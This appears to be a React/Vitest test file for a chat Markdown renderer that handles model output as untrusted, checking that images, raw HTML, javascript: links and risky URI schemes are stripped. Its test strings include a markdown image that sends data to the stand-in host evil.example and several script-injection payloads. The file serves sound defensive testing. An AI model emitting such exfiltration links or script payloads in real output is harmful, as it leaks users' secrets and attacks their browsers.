import { render, screen } from '@testing-library/react';
import { describe, expect, it } from 'vitest';
import { isObsidianOpenUri } from '../components/chat/links.ts';
import { Markdown } from '../components/chat/Markdown.tsx';

describe('Markdown (untrusted model output)', () => {
  it('never renders <img> for markdown images (zero-click exfil)', () => {
    const { container } = render(<Markdown>{'![chart](https://evil.example/x?d=secret)'}</Markdown>);
    expect(container.querySelector('img')).toBeNull();
    const link = screen.getByRole('link', { name: /chart/ });
    expect(link.getAttribute('rel')).toBe('noopener noreferrer');
  });

  it('drops raw HTML and javascript: links', () => {
    const { container } = render(
      <Markdown>{'<script>alert(1)</script><b onclick="x">hi</b> [x](javascript:alert(1))'}</Markdown>,
    );
    expect(container.querySelector('script, b[onclick]')).toBeNull();
    const a = container.querySelector('a');
    expect(a?.getAttribute('href') ?? '').not.toMatch(/^javascript:/i);
  });

  it('shows the host next to external links so hidden targets are visible', () => {
    render(<Markdown>{'[docs](https://evil.example/x?d=secret)'}</Markdown>);
    expect(screen.getByText('evil.example')).toBeTruthy();
    expect(screen.getByRole('link', { name: /docs.*evil\.example/ })).toBeTruthy();
  });

  it('allows obsidian://open links (no new tab) but drops other obsidian actions', () => {
    const { container } = render(
      <Markdown>
        {'[ok](obsidian://open?vault=V&file=Wiki%2FNote) [new](obsidian://new?vault=V&name=x) [js](javascript:alert(1)) [x](obsidian://open?vault=V&file=a&cmd=b)'}
      </Markdown>,
    );
    const ok = screen.getByRole('link', { name: 'ok' });
    expect(ok.getAttribute('href')).toBe('obsidian://open?vault=V&file=Wiki%2FNote');
    expect(ok.getAttribute('target')).toBeNull();
    const hrefs = [...container.querySelectorAll('a')].map((a) => a.getAttribute('href') ?? '');
    expect(hrefs.filter((h) => h.startsWith('obsidian://'))).toEqual([ok.getAttribute('href')]);
    expect(hrefs.some((h) => /^javascript:/i.test(h))).toBe(false);
  });

  it('drops schemes the default transform allows (irc, ircs, xmpp) but keeps http, mailto and relative', () => {
    const { container } = render(
      <Markdown>
        {'[a](irc://x/y) [b](ircs://x/y) [c](xmpp:u@x) [d](https://ok.example/p) [e](mailto:u@x) [f](/rel/p?q=a:b)'}
      </Markdown>,
    );
    const hrefs = [...container.querySelectorAll('a[href]')].map((a) => a.getAttribute('href'));
    expect(hrefs.filter((h) => /^(ircs?|xmpp):/i.test(h ?? ''))).toEqual([]);
    expect(hrefs).toEqual(expect.arrayContaining(['https://ok.example/p', 'mailto:u@x', '/rel/p?q=a:b']));
  });
});

describe('isObsidianOpenUri', () => {
  it.each([
    ['obsidian://open?vault=V&file=a%2Fb', true],
    ['obsidian://open?vault=V', false],
    ['obsidian://open?file=x', false],
    ['obsidian://new?vault=V&file=x', false],
    ['obsidian://open?vault=V&file=x&extra=1', false],
    ['obsidian://hook-get-address?vault=V&file=x', false],
    ['https://open?vault=V&file=x', false],
  ])('%s -> %s', (u, expected) => {
    expect(isObsidianOpenUri(u)).toBe(expected);
  });
});
